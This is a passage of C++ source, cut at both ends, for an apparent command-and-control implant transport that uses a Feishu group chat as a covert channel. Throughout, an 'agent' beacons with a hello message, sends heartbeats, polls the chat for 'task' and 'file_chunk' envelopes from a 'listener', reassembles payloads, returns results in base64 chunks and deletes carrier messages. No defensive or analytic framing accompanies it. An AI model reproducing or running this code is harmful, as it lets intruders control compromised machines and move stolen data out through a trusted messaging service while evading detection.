	BYTE* response=NULL;ULONG size=0;DWORD status=0;if(!HttpRequest("POST","/open-apis/im/v1/chats?user_id_type=open_id",body,TRUE,&response,&size,&status,TRUE))return FALSE;
	TransportJsonDocument* doc=TransportJsonParse(response,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(response);if(!doc||!doc->Root||!BusinessOK(doc->Root,status)){if(doc)TransportJsonFree(doc);return FALSE;}
	TransportJsonValue* data=TransportJsonObjectGet(doc->Root,"data");const CHAR* id=data?TransportJsonObjectGetString(data,"chat_id"):NULL;*out_id=id?TransportStringCopy(id,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;TransportJsonFree(doc);if(!*out_id)return FALSE;FSGC_INFO("agent-owned chat created id=%s",*out_id);return TRUE;
}

BOOL ConnectorFeishuGroupChat::ResolveRuntimeState()
{
	return listener_id&&agent_id_hex&&TransportStringLength(listener_id)==32&&TransportStringLength(agent_id_hex)==8;
}

BOOL ConnectorFeishuGroupChat::ResolveOrCreateAgentOwnedResources()
{
	if(chat_id){CHAR* tenant=NULL;if(GetAndVerifyChat(chat_id,&tenant)){if(tenant&&!tenant_key)tenant_key=tenant;else if(tenant)ApiWin->LocalFree(tenant);return TRUE;}ApiWin->LocalFree(chat_id);chat_id=NULL;}
	CHAR** ids=NULL;ULONG count=0;if(!ListChats(&ids,&count))return FALSE;
	if(count){ULONG selected=0;for(ULONG i=1;i<count;i++)if(strcmp(ids[i],ids[selected])<0)selected=i;chat_id=TransportStringCopy(ids[selected],(TransportLocalAllocFn)ApiWin->LocalAlloc);for(ULONG i=0;i<count;i++)if(ids[i])ApiWin->LocalFree(ids[i]);ApiWin->LocalFree(ids);if(!chat_id)return FALSE;SaveCheckpoint();return TRUE;}
	ApiWin->LocalFree(ids);if(!SaveCheckpoint())return FALSE;if(!CreateChat(&chat_id))return FALSE;if(!SaveCheckpoint())return FALSE;
	ULONG delays[5]={1000,2000,4000,8000,15000};for(ULONG i=0;i<5;i++){CHAR* tenant=NULL;if(GetAndVerifyChat(chat_id,&tenant)){if(tenant&&!tenant_key)tenant_key=tenant;else if(tenant)ApiWin->LocalFree(tenant);CHAR** visible=NULL;ULONG visibleCount=0;if(ListChats(&visible,&visibleCount)){BOOL found=FALSE;for(ULONG j=0;j<visibleCount;j++){if(TransportStringEqual(visible[j],chat_id))found=TRUE;ApiWin->LocalFree(visible[j]);}ApiWin->LocalFree(visible);if(found){SaveCheckpoint();return TRUE;}}}ApiWin->Sleep(delays[i]);}
	return FALSE;
}

BOOL ConnectorFeishuGroupChat::VerifyAgentOwnedResources()
{
	CHAR* tenant=NULL;BOOL ok=chat_id&&GetAndVerifyChat(chat_id,&tenant);if(ok&&tenant){if(!tenant_key)tenant_key=tenant;else ApiWin->LocalFree(tenant);}return ok;
}

void ConnectorFeishuGroupChat::FreeEnvelope(FSGCEnvelope* e)
{
	if(!e)return;CHAR** values[]={&e->protocol,&e->listener_id,&e->agent_id,&e->direction,&e->created_by,&e->kind,&e->msg_id,&e->correlation_id,&e->created_at,&e->expires_at,&e->encoding,&e->payload_sha256,&e->chunk_sha256,&e->data};
	for(ULONG i=0;i<sizeof(values)/sizeof(values[0]);i++)if(*values[i]){ApiWin->LocalFree(*values[i]);*values[i]=NULL;}memset(e,0,sizeof(*e));
}

BOOL ConnectorFeishuGroupChat::DecodeTextEnvelope(const CHAR* content,FSGCEnvelope* e)
{
	if(!content||!e)return FALSE;memset(e,0,sizeof(*e));
	TransportJsonDocument* outer=TransportJsonParse((BYTE*)content,TransportStringLength(content),(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);
	if(!outer||!outer->Root){if(outer)TransportJsonFree(outer);return FALSE;}const CHAR* text=TransportJsonObjectGetString(outer->Root,"text");CHAR* envelopeText=text?TransportStringCopy(text,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;TransportJsonFree(outer);
	if(!envelopeText||!TransportStringLength(envelopeText)){if(envelopeText)ApiWin->LocalFree(envelopeText);return FALSE;}
	ULONG len=TransportStringLength(envelopeText);if(len>=MAX_ENVELOPE_PARSE_SIZE){ApiWin->LocalFree(envelopeText);return FALSE;}
	TransportJsonDocument* doc=TransportJsonParse((BYTE*)envelopeText,len,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(envelopeText);if(!doc||!doc->Root){if(doc)TransportJsonFree(doc);return FALSE;}
	LONGLONG v=0,g=0,index=0,total=0,payload=0,chunk=0;BOOL ok=TransportJsonObjectGetInt64(doc->Root,"v",&v)&&TransportJsonObjectGetInt64(doc->Root,"generation",&g)&&TransportJsonObjectGetInt64(doc->Root,"chunk_index",&index)&&TransportJsonObjectGetInt64(doc->Root,"chunk_total",&total)&&TransportJsonObjectGetInt64(doc->Root,"payload_size",&payload)&&TransportJsonObjectGetInt64(doc->Root,"chunk_size",&chunk);
	const CHAR* protocol=TransportJsonObjectGetString(doc->Root,"protocol"),*lid=TransportJsonObjectGetString(doc->Root,"listener_id"),*aid=TransportJsonObjectGetString(doc->Root,"agent_id"),*direction=TransportJsonObjectGetString(doc->Root,"direction"),*creator=TransportJsonObjectGetString(doc->Root,"created_by"),*kind=TransportJsonObjectGetString(doc->Root,"kind"),*msg=TransportJsonObjectGetString(doc->Root,"msg_id"),*correlation=TransportJsonObjectGetString(doc->Root,"correlation_id"),*created=TransportJsonObjectGetString(doc->Root,"created_at"),*expires=TransportJsonObjectGetString(doc->Root,"expires_at"),*encoding=TransportJsonObjectGetString(doc->Root,"encoding"),*payloadHash=TransportJsonObjectGetString(doc->Root,"payload_sha256"),*chunkHash=TransportJsonObjectGetString(doc->Root,"chunk_sha256"),*data=TransportJsonObjectGetString(doc->Root,"data");
	if(ok&&v==1&&g>0&&index>=0&&total>=1&&payload>=0&&chunk>=0&&protocol&&lid&&aid&&direction&&creator&&kind&&msg&&created&&expires&&encoding&&payloadHash&&chunkHash&&data){
		e->protocol=TransportStringCopy(protocol,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->listener_id=TransportStringCopy(lid,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->generation=(ULONG)g;e->agent_id=TransportStringCopy(aid,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->direction=TransportStringCopy(direction,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->created_by=TransportStringCopy(creator,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->kind=TransportStringCopy(kind,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->msg_id=TransportStringCopy(msg,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(correlation)e->correlation_id=TransportStringCopy(correlation,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->created_at=TransportStringCopy(created,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->expires_at=TransportStringCopy(expires,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->chunk_index=(ULONG)index;e->chunk_total=(ULONG)total;e->payload_size=(ULONGLONG)payload;e->chunk_size=(ULONG)chunk;e->encoding=TransportStringCopy(encoding,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->payload_sha256=TransportStringCopy(payloadHash,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->chunk_sha256=TransportStringCopy(chunkHash,(TransportLocalAllocFn)ApiWin->LocalAlloc);e->data=TransportStringCopy(data,(TransportLocalAllocFn)ApiWin->LocalAlloc);
	}
	TransportJsonFree(doc);if(!ok||!e->protocol||!e->listener_id||!e->agent_id||!e->direction||!e->created_by||!e->kind||!e->msg_id||!e->payload_sha256||!e->chunk_sha256||!e->data){FreeEnvelope(e);return FALSE;}return TRUE;
}

BOOL ConnectorFeishuGroupChat::ValidateInboundEnvelope(const FSGCEnvelope* e)
{
	if(!e||!TransportStringEqual(e->protocol,FSGC_PROTOCOL)||!TransportStringEqual(e->listener_id,listener_id)||e->generation!=generation||!TransportStringEqual(e->agent_id,agent_id_hex)||!TransportStringEqual(e->direction,"listener_to_agent")||!TransportStringEqual(e->created_by,"listener")||!TransportStringEqual(e->encoding,"base64"))return FALSE;
	if(e->chunk_total<1||e->chunk_total>MAX_CHUNKS||e->chunk_index>=e->chunk_total||e->payload_size>MAX_LOGICAL_SIZE||e->chunk_size>CHUNK_RAW_SIZE||TransportStringLength(e->payload_sha256)!=64||TransportStringLength(e->chunk_sha256)!=64)return FALSE;
	return TransportStringEqual(e->kind,"server_hello")||TransportStringEqual(e->kind,"task")||TransportStringEqual(e->kind,"file_chunk");
}

BOOL ConnectorFeishuGroupChat::SendEnvelope(const FSGCEnvelope* e,CHAR** out_message_id)
{
	if(out_message_id)*out_message_id=NULL;CHAR* envelope=BuildEnvelopeJSON(e);if(!envelope)return FALSE;CHAR* content=BuildTextContent(envelope);if(!content){ApiWin->LocalFree(envelope);return FALSE;}
	CHAR uuid[48];UUIDFor(e->msg_id,e->chunk_index,uuid);ULONG cap=TransportStringLength(chat_id)*2+TransportStringLength(content)*2+512;CHAR* body=(CHAR*)ApiWin->LocalAlloc(LPTR,cap);if(!body){ApiWin->LocalFree(content);ApiWin->LocalFree(envelope);return FALSE;}ULONG n=0;
	BOOL built=AppendRaw(body,cap,&n,"{\"receive_id\":\"")&&TransportJsonAppendEscaped(body,cap,&n,chat_id)&&AppendRaw(body,cap,&n,"\",\"msg_type\":\"text\",\"content\":\"")&&TransportJsonAppendEscaped(body,cap,&n,content)&&AppendRaw(body,cap,&n,"\",\"uuid\":\"")&&AppendRaw(body,cap,&n,uuid)&&AppendRaw(body,cap,&n,"\"}");
	if(!built||n>153600){ApiWin->LocalFree(body);ApiWin->LocalFree(content);ApiWin->LocalFree(envelope);FSGC_ERROR("serialized text request rejected bytes=%lu",n);return FALSE;}
	BYTE* response=NULL;ULONG size=0;DWORD status=0;BOOL sent=HttpRequest("POST","/open-apis/im/v1/messages?receive_id_type=chat_id",body,TRUE,&response,&size,&status,TRUE);ApiWin->LocalFree(body);if(!sent){ApiWin->LocalFree(content);ApiWin->LocalFree(envelope);return FALSE;}
	TransportJsonDocument* doc=TransportJsonParse(response,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(response);if(!doc||!doc->Root||!BusinessOK(doc->Root,status)){if(doc)TransportJsonFree(doc);ApiWin->LocalFree(content);ApiWin->LocalFree(envelope);return FALSE;}
	TransportJsonValue* data=TransportJsonObjectGet(doc->Root,"data");const CHAR* id=data?TransportJsonObjectGetString(data,"message_id"):NULL;const CHAR* cid=data?TransportJsonObjectGetString(data,"chat_id"):NULL;const CHAR* type=data?TransportJsonObjectGetString(data,"msg_type"):NULL;TransportJsonValue* bodyNode=data?TransportJsonObjectGet(data,"body"):NULL;const CHAR* echoed=bodyNode?TransportJsonObjectGetString(bodyNode,"content"):NULL;
	CHAR* owned=id?TransportStringCopy(id,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;FSGCEnvelope echoedEnvelope;BOOL valid=owned&&cid&&type&&echoed&&TransportStringEqual(cid,chat_id)&&TransportStringEqual(type,"text")&&TransportStringEqual(echoed,content)&&DecodeTextEnvelope(echoed,&echoedEnvelope)&&TransportStringEqual(echoedEnvelope.msg_id,e->msg_id)&&echoedEnvelope.chunk_index==e->chunk_index;FreeEnvelope(&echoedEnvelope);TransportJsonFree(doc);ApiWin->LocalFree(content);ApiWin->LocalFree(envelope);
	if(!valid){if(owned)ApiWin->LocalFree(owned);return FALSE;}
	BOOL directVerified=FALSE;ULONG delays[5]={1000,2000,4000,8000,15000};for(ULONG attempt=0;attempt<5&&!directVerified;attempt++){CHAR* encoded=TransportUrlEncode(owned,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!encoded)break;CHAR getPath[2048];ApiWin->snprintf(getPath,sizeof(getPath),"/open-apis/im/v1/messages/%s?user_id_type=open_id",encoded);ApiWin->LocalFree(encoded);BYTE* got=NULL;ULONG gotSize=0;DWORD gotStatus=0;if(HttpRequest("GET",getPath,NULL,TRUE,&got,&gotSize,&gotStatus,TRUE)){TransportJsonDocument* getDoc=TransportJsonParse(got,gotSize,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(got);if(getDoc&&getDoc->Root&&BusinessOK(getDoc->Root,gotStatus)){TransportJsonValue* getData=TransportJsonObjectGet(getDoc->Root,"data");TransportJsonValue* items=getData?TransportJsonObjectGet(getData,"items"):NULL;if(items&&TransportJsonArraySize(items)==1){TransportJsonValue* one=TransportJsonArrayGet(items,0);const CHAR* mid=TransportJsonObjectGetString(one,"message_id"),*mcid=TransportJsonObjectGetString(one,"chat_id"),*mtype=TransportJsonObjectGetString(one,"msg_type");TransportJsonValue* mb=TransportJsonObjectGet(one,"body");const CHAR* mcontent=mb?TransportJsonObjectGetString(mb,"content"):NULL;FSGCEnvelope roundtrip;if(mid&&mcid&&mtype&&mcontent&&TransportStringEqual(mid,owned)&&TransportStringEqual(mcid,chat_id)&&TransportStringEqual(mtype,"text")&&DecodeTextEnvelope(mcontent,&roundtrip)){directVerified=TransportStringEqual(roundtrip.msg_id,e->msg_id)&&roundtrip.chunk_index==e->chunk_index;FreeEnvelope(&roundtrip);}}}if(getDoc)TransportJsonFree(getDoc);}if(!directVerified)::Sleep(delays[attempt]);}
	if(!directVerified){ApiWin->LocalFree(owned);return FALSE;}FSGC_DEBUG("send_message id=%s chunk=%lu/%lu",owned,e->chunk_index+1,e->chunk_total);if(out_message_id)*out_message_id=owned;else ApiWin->LocalFree(owned);return TRUE;
}

BOOL ConnectorFeishuGroupChat::SendDataChunked(const BYTE* data,ULONG size,const CHAR* kind)
{
	if(!kind||size>MAX_LOGICAL_SIZE||(size&& !data))return FALSE;ULONG total=size?(size+CHUNK_RAW_SIZE-1)/CHUNK_RAW_SIZE:1;if(total>MAX_CHUNKS)return FALSE;CHAR logical[33],payloadHash[65],created[32],expires[32];NewLogicalID(logical);SHA256Hex(data,size,payloadHash);FormatRFC3339(created,FALSE);FormatRFC3339(expires,TRUE);
	for(ULONG i=0;i<total;i++){ULONG offset=i*CHUNK_RAW_SIZE,partSize=size?((size-offset)>CHUNK_RAW_SIZE?CHUNK_RAW_SIZE:size-offset):0;CHAR partHash[65];SHA256Hex(data?data+offset:NULL,partSize,partHash);CHAR* encoded=TransportBase64Encode(data?data+offset:NULL,partSize,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!encoded&&partSize)return FALSE;if(!encoded)encoded=TransportStringCopy("",(TransportLocalAllocFn)ApiWin->LocalAlloc);
		FSGCEnvelope e={0};e.protocol=(CHAR*)FSGC_PROTOCOL;e.listener_id=listener_id;e.generation=generation;e.agent_id=agent_id_hex;e.direction=(CHAR*)"agent_to_listener";e.created_by=(CHAR*)"agent";e.kind=(CHAR*)kind;e.msg_id=logical;e.correlation_id=TransportStringEqual(kind,"result")?task_correlation_id:NULL;e.created_at=created;e.expires_at=expires;e.chunk_index=i;e.chunk_total=total;e.payload_size=size;e.chunk_size=partSize;e.encoding=(CHAR*)"base64";e.payload_sha256=payloadHash;e.chunk_sha256=partHash;e.data=encoded;
		CHAR* physical=NULL;BOOL ok=SendEnvelope(&e,&physical);ApiWin->LocalFree(encoded);if(!ok)return FALSE;if(TransportStringEqual(kind,"hello")&&i==0){if(hello_message_id)ApiWin->LocalFree(hello_message_id);if(hello_logical_id)ApiWin->LocalFree(hello_logical_id);hello_message_id=physical;hello_logical_id=TransportStringCopy(logical,(TransportLocalAllocFn)ApiWin->LocalAlloc);physical=NULL;SaveCheckpoint();}if(physical)ApiWin->LocalFree(physical);if(i+1<total)::Sleep(250);}
	return TRUE;
}

BOOL ConnectorFeishuGroupChat::SendHeartbeat(){return SendDataChunked(NULL,0,"heartbeat");}
BOOL ConnectorFeishuGroupChat::SendResult(const BYTE* data,ULONG size){return SendDataChunked(data,size,"result");}

BOOL ConnectorFeishuGroupChat::DoHandshake()
{
	if(!hello_message_id){if(!SendDataChunked(beat_data,beat_data_size,"hello"))return FALSE;}active_handshake=FALSE;return WaitForServerHello();
}

BOOL ConnectorFeishuGroupChat::WaitForServerHello()
{
	ULONGLONG started=FSGCTickMillis();while(FSGCTickMillis()-started<15ULL*60ULL*1000ULL){if(PollTasks()&&active_handshake){connected=TRUE;SaveCheckpoint();return TRUE;}ApiWin->Sleep(2000);}return FALSE;
}

BOOL ConnectorFeishuGroupChat::ProcessMessageCandidate(TransportJsonValue* item)
{
	if(!item)return TRUE;const CHAR* id=TransportJsonObjectGetString(item,"message_id"),*cid=TransportJsonObjectGetString(item,"chat_id"),*type=TransportJsonObjectGetString(item,"msg_type"),*created=TransportJsonObjectGetString(item,"create_time");TransportJsonValue* sender=TransportJsonObjectGet(item,"sender");const CHAR* senderID=sender?TransportJsonObjectGetString(sender,"id"):NULL;BOOL deleted=FALSE;TransportJsonObjectGetBool(item,"deleted",&deleted);
	if(!id||!cid||!type||!senderID||deleted||!TransportStringEqual(cid,chat_id)||!TransportStringEqual(type,"text"))return TRUE;
	TransportJsonValue* body=TransportJsonObjectGet(item,"body");const CHAR* content=body?TransportJsonObjectGetString(body,"content"):NULL;if(!content){FSGC_WARN("positive chat/text candidate missing body.content id=%s",id);return TRUE;}
	FSGCEnvelope e;if(!DecodeTextEnvelope(content,&e)){FSGC_WARN("quarantined malformed text wrapper id=%s",id);return TRUE;}
	if(!ValidateInboundEnvelope(&e)){FreeEnvelope(&e);return TRUE;}
	if(created&&(!high_water_time||strcmp(created,high_water_time)>0)){if(high_water_time)ApiWin->LocalFree(high_water_time);high_water_time=TransportStringCopy(created,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(high_water_id)ApiWin->LocalFree(high_water_id);high_water_id=TransportStringCopy(id,(TransportLocalAllocFn)ApiWin->LocalAlloc);}
	if(TransportStringEqual(e.kind,"server_hello")){
		if(e.correlation_id&&hello_logical_id&&TransportStringEqual(e.correlation_id,hello_logical_id)&&e.chunk_total==1&&e.chunk_index==0&&e.chunk_size==0&&e.payload_size==0){
			active_handshake=TRUE;SaveCheckpoint();DeleteCarrier(id,TRUE);RememberPhysical(id);FSGC_INFO("server_hello accepted id=%s",id);
		}
		FreeEnvelope(&e);return TRUE;
	}
	if(!active_handshake||!connected||recv_buffer){FreeEnvelope(&e);return TRUE;}
	if(SeenPhysical(id)){FreeEnvelope(&e);return TRUE;}
	if(SeenLogical(e.msg_id)){DeleteCarrier(id,TRUE);RememberPhysical(id);FreeEnvelope(&e);return TRUE;}
	AcceptTaskChunk(&e,id);FreeEnvelope(&e);return TRUE;
}

BOOL ConnectorFeishuGroupChat::ProcessListPage(TransportJsonValue* root,BOOL* has_more,CHAR** next_token)
{
	if(!root||!has_more||!next_token)return FALSE;*has_more=FALSE;*next_token=NULL;TransportJsonValue* data=TransportJsonObjectGet(root,"data");if(!data||!TransportJsonObjectGetBool(data,"has_more",has_more))return FALSE;
	const CHAR* next=TransportJsonObjectGetString(data,"page_token");if(next)*next_token=TransportStringCopy(next,(TransportLocalAllocFn)ApiWin->LocalAlloc);
	TransportJsonValue* items=TransportJsonObjectGet(data,"items");if(!items)return FALSE;ULONG count=TransportJsonArraySize(items);FSGC_DEBUG("message page items=%lu has_more=%d",count,*has_more);
	for(ULONG i=0;i<count;i++)if(!ProcessMessageCandidate(TransportJsonArrayGet(items,i)))return FALSE;return TRUE;
}

BOOL ConnectorFeishuGroupChat::PollTasks()
{
	if(!chat_id)return FALSE;CHAR* cursor=message_page_token?TransportStringCopy(message_page_token,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;CHAR* seen[16]={0};ULONG seenCount=0;ULONGLONG deadline=FSGCTickMillis()+8000;BOOL ok=TRUE;
	for(ULONG page=0;page<8&&FSGCTickMillis()<deadline;page++){
		CHAR path[4096];CHAR* encodedChat=TransportUrlEncode(chat_id,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!encodedChat){ok=FALSE;break;}
		CHAR* encodedCursor=cursor?TransportUrlEncode(cursor,(TransportLocalAllocFn)ApiWin->LocalAlloc):NULL;
		CHAR start[64]={0};if(!cursor&&high_water_time){LONGLONG milliseconds=FSGCParsePositiveDecimal(high_water_time);if(milliseconds>120000){LONGLONG seconds=milliseconds/1000;if(seconds>120)ApiWin->snprintf(start,sizeof(start),"&start_time=%lld",seconds-120);}}
		if(encodedCursor)ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/messages?container_id_type=chat&container_id=%s&sort_type=ByCreateTimeAsc&page_size=50&page_token=%s",encodedChat,encodedCursor);
		else ApiWin->snprintf(path,sizeof(path),"/open-apis/im/v1/messages?container_id_type=chat&container_id=%s&sort_type=ByCreateTimeAsc&page_size=50%s",encodedChat,start);
		ApiWin->LocalFree(encodedChat);if(encodedCursor)ApiWin->LocalFree(encodedCursor);
		BYTE* response=NULL;ULONG size=0;DWORD status=0;if(!HttpRequest("GET",path,NULL,TRUE,&response,&size,&status,TRUE)){ok=FALSE;break;}
		TransportJsonDocument* doc=TransportJsonParse(response,size,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);ApiWin->LocalFree(response);if(!doc||!doc->Root||!BusinessOK(doc->Root,status)){if(doc)TransportJsonFree(doc);ok=FALSE;break;}
		BOOL more=FALSE;CHAR* next=NULL;ok=ProcessListPage(doc->Root,&more,&next);TransportJsonFree(doc);if(!ok){if(next)ApiWin->LocalFree(next);break;}
		if(cursor){ApiWin->LocalFree(cursor);cursor=NULL;}if(!more){if(next)ApiWin->LocalFree(next);if(message_page_token){ApiWin->LocalFree(message_page_token);message_page_token=NULL;}SaveCheckpoint();break;}
		if(!next||!TransportStringLength(next)){if(next)ApiWin->LocalFree(next);ok=FALSE;break;}for(ULONG i=0;i<seenCount;i++)if(TransportStringEqual(seen[i],next))ok=FALSE;if(!ok){ApiWin->LocalFree(next);break;}
		if(seenCount<16)seen[seenCount++]=TransportStringCopy(next,(TransportLocalAllocFn)ApiWin->LocalAlloc);cursor=next;if(message_page_token)ApiWin->LocalFree(message_page_token);message_page_token=TransportStringCopy(cursor,(TransportLocalAllocFn)ApiWin->LocalAlloc);SaveCheckpoint();
	}
	if(cursor)ApiWin->LocalFree(cursor);for(ULONG i=0;i<seenCount;i++)if(seen[i])ApiWin->LocalFree(seen[i]);return ok;
}

BOOL ConnectorFeishuGroupChat::OpenChunkTempFile(const CHAR* msg_id)
{
	if(!msg_id||chunk_temp_file!=INVALID_HANDLE_VALUE)return FALSE;CHAR path[260];ApiWin->snprintf(path,sizeof(path),"fsgc_%s_%s.tmp",agent_id_hex,msg_id);chunk_temp_path=TransportStringCopy(path,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!chunk_temp_path)return FALSE;
	chunk_temp_file=ApiWin->CreateFileA(chunk_temp_path,0x40000000|0x80000000,0x00000001,NULL,1,0x00000100,NULL);if(chunk_temp_file==INVALID_HANDLE_VALUE){ApiWin->LocalFree(chunk_temp_path);chunk_temp_path=NULL;return FALSE;}return TRUE;
}

BOOL ConnectorFeishuGroupChat::WriteChunkToTempFile(ULONG seq,const BYTE* data,ULONG size)
{
	if(chunk_temp_file==INVALID_HANDLE_VALUE||seq>=chunk_total||size>chunk_raw_stride||(size&& !data)||seq>MAX_LOGICAL_SIZE/chunk_raw_stride)return FALSE;LARGE_INTEGER offset;offset.QuadPart=(LONGLONG)((ULONGLONG)seq*(ULONGLONG)chunk_raw_stride);if(!func->SetFilePointerEx(chunk_temp_file,offset,NULL,0))return FALSE;
	ULONG written=0;while(written<size){DWORD step=0;if(!ApiWin->WriteFile(chunk_temp_file,data+written,size-written,&step,NULL)||!step)return FALSE;written+=step;}return TRUE;
}

BOOL ConnectorFeishuGroupChat::ReadChunkTempFile(BYTE** out_data,ULONG* out_size)
{
	if(!out_data||!out_size||chunk_temp_file==INVALID_HANDLE_VALUE||chunk_payload_size>0xffffffffULL)return FALSE;*out_data=NULL;*out_size=0;LARGE_INTEGER end;if(!func->GetFileSizeEx(chunk_temp_file,&end)||end.QuadPart!=(LONGLONG)chunk_payload_size)return FALSE;LARGE_INTEGER zero;zero.QuadPart=0;if(!func->SetFilePointerEx(chunk_temp_file,zero,NULL,0))return FALSE;
	BYTE* data=(BYTE*)ApiWin->LocalAlloc(LPTR,(ULONG)chunk_payload_size? (ULONG)chunk_payload_size:1);if(!data)return FALSE;ULONG read=0;while(read<(ULONG)chunk_payload_size){DWORD got=0;if(!ApiWin->ReadFile(chunk_temp_file,data+read,(ULONG)chunk_payload_size-read,&got,NULL)||!got){ApiWin->LocalFree(data);return FALSE;}read+=got;}*out_data=data;*out_size=read;return TRUE;
}

BOOL ConnectorFeishuGroupChat::FinalizeChunkAssembly(BYTE** out_data,ULONG* out_size)
{
	if(!out_data||!out_size||chunk_count!=chunk_total||!chunk_seen||!chunk_part_sizes||!chunk_payload_sha256)return FALSE;ULONGLONG total=0;
	for(ULONG i=0;i<chunk_total;i++){if(!chunk_seen[i])return FALSE;if(i+1<chunk_total&&chunk_part_sizes[i]!=chunk_raw_stride)return FALSE;if(chunk_part_sizes[i]>chunk_raw_stride||total>MAX_LOGICAL_SIZE-chunk_part_sizes[i])return FALSE;total+=chunk_part_sizes[i];}
	if(total!=chunk_payload_size||!func->FlushFileBuffers(chunk_temp_file))return FALSE;BYTE* data=NULL;ULONG size=0;if(!ReadChunkTempFile(&data,&size))return FALSE;CHAR digest[65];SHA256Hex(data,size,digest);if(!ConstantHexEqual(digest,chunk_payload_sha256)){ApiWin->LocalFree(data);return FALSE;}
	pending_ack_ids=(CHAR**)ApiWin->LocalAlloc(LPTR,chunk_total*sizeof(CHAR*));if(!pending_ack_ids){ApiWin->LocalFree(data);return FALSE;}for(ULONG i=0;i<chunk_total;i++){pending_ack_ids[i]=chunk_object_ids[i];chunk_object_ids[i]=NULL;}pending_ack_count=chunk_total;if(task_correlation_id)ApiWin->LocalFree(task_correlation_id);task_correlation_id=TransportStringCopy(chunk_msg_id,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!task_correlation_id){ApiWin->LocalFree(data);return FALSE;}*out_data=data;*out_size=size;RememberLogical(chunk_msg_id);if(!SaveCheckpoint()){ApiWin->LocalFree(data);*out_data=NULL;*out_size=0;return FALSE;}return TRUE;
}

BOOL ConnectorFeishuGroupChat::AcceptTaskChunk(const FSGCEnvelope* e,const CHAR* physical_id)
{
	if(!e||!physical_id||!ValidateInboundEnvelope(e)||(!TransportStringEqual(e->kind,"task")&&!TransportStringEqual(e->kind,"file_chunk")))return FALSE;ULONG decodedSize=0;BYTE* decoded=TransportBase64Decode(e->data,&decodedSize,(TransportLocalAllocFn)ApiWin->LocalAlloc,(TransportLocalFreeFn)ApiWin->LocalFree);if(!decoded&&decodedSize)return FALSE;CHAR digest[65];SHA256Hex(decoded,decodedSize,digest);if(decodedSize!=e->chunk_size||!ConstantHexEqual(digest,e->chunk_sha256)){if(decoded)ApiWin->LocalFree(decoded);return FALSE;}
	if(!chunk_msg_id){chunk_msg_id=TransportStringCopy(e->msg_id,(TransportLocalAllocFn)ApiWin->LocalAlloc);chunk_total=e->chunk_total;chunk_count=0;chunk_raw_stride=CHUNK_RAW_SIZE;chunk_payload_size=e->payload_size;chunk_payload_sha256=TransportStringCopy(e->payload_sha256,(TransportLocalAllocFn)ApiWin->LocalAlloc);chunk_seen=(BYTE*)ApiWin->LocalAlloc(LPTR,chunk_total);chunk_part_sizes=(ULONG*)ApiWin->LocalAlloc(LPTR,chunk_total*sizeof(ULONG));chunk_part_hashes=(CHAR**)ApiWin->LocalAlloc(LPTR,chunk_total*sizeof(CHAR*));chunk_object_ids=(CHAR**)ApiWin->LocalAlloc(LPTR,chunk_total*sizeof(CHAR*));if(!chunk_msg_id||!chunk_payload_sha256||!chunk_seen||!chunk_part_sizes||!chunk_part_hashes||!chunk_object_ids||!OpenChunkTempFile(e->msg_id)){if(decoded)ApiWin->LocalFree(decoded);ResetChunkState();return FALSE;}}
	else if(!TransportStringEqual(chunk_msg_id,e->msg_id)){if(decoded)ApiWin->LocalFree(decoded);return TRUE;}
	if(chunk_total!=e->chunk_total||chunk_payload_size!=e->payload_size||!ConstantHexEqual(chunk_payload_sha256,e->payload_sha256)){if(decoded)ApiWin->LocalFree(decoded);ResetChunkState();return FALSE;}
	if(chunk_seen[e->chunk_index]){BOOL same=chunk_part_sizes[e->chunk_index]==decodedSize&&ConstantHexEqual(chunk_part_hashes[e->chunk_index],e->chunk_sha256);if(decoded)ApiWin->LocalFree(decoded);if(!same)ResetChunkState();return same;}
	if(!WriteChunkToTempFile(e->chunk_index,decoded,decodedSize)){if(decoded)ApiWin->LocalFree(decoded);ResetChunkState();return FALSE;}if(decoded)ApiWin->LocalFree(decoded);
	chunk_seen[e->chunk_index]=1;chunk_part_sizes[e->chunk_index]=decodedSize;chunk_part_hashes[e->chunk_index]=TransportStringCopy(e->chunk_sha256,(TransportLocalAllocFn)ApiWin->LocalAlloc);chunk_object_ids[e->chunk_index]=TransportStringCopy(physical_id,(TransportLocalAllocFn)ApiWin->LocalAlloc);if(!chunk_part_hashes[e->chunk_index]||!chunk_object_ids[e->chunk_index]){ResetChunkState();return FALSE;}chunk_count++;FSGC_DEBUG("task chunk msg=%s index=%lu/%lu raw=%lu",e->msg_id,e->chunk_index+1,e->chunk_total,decodedSize);
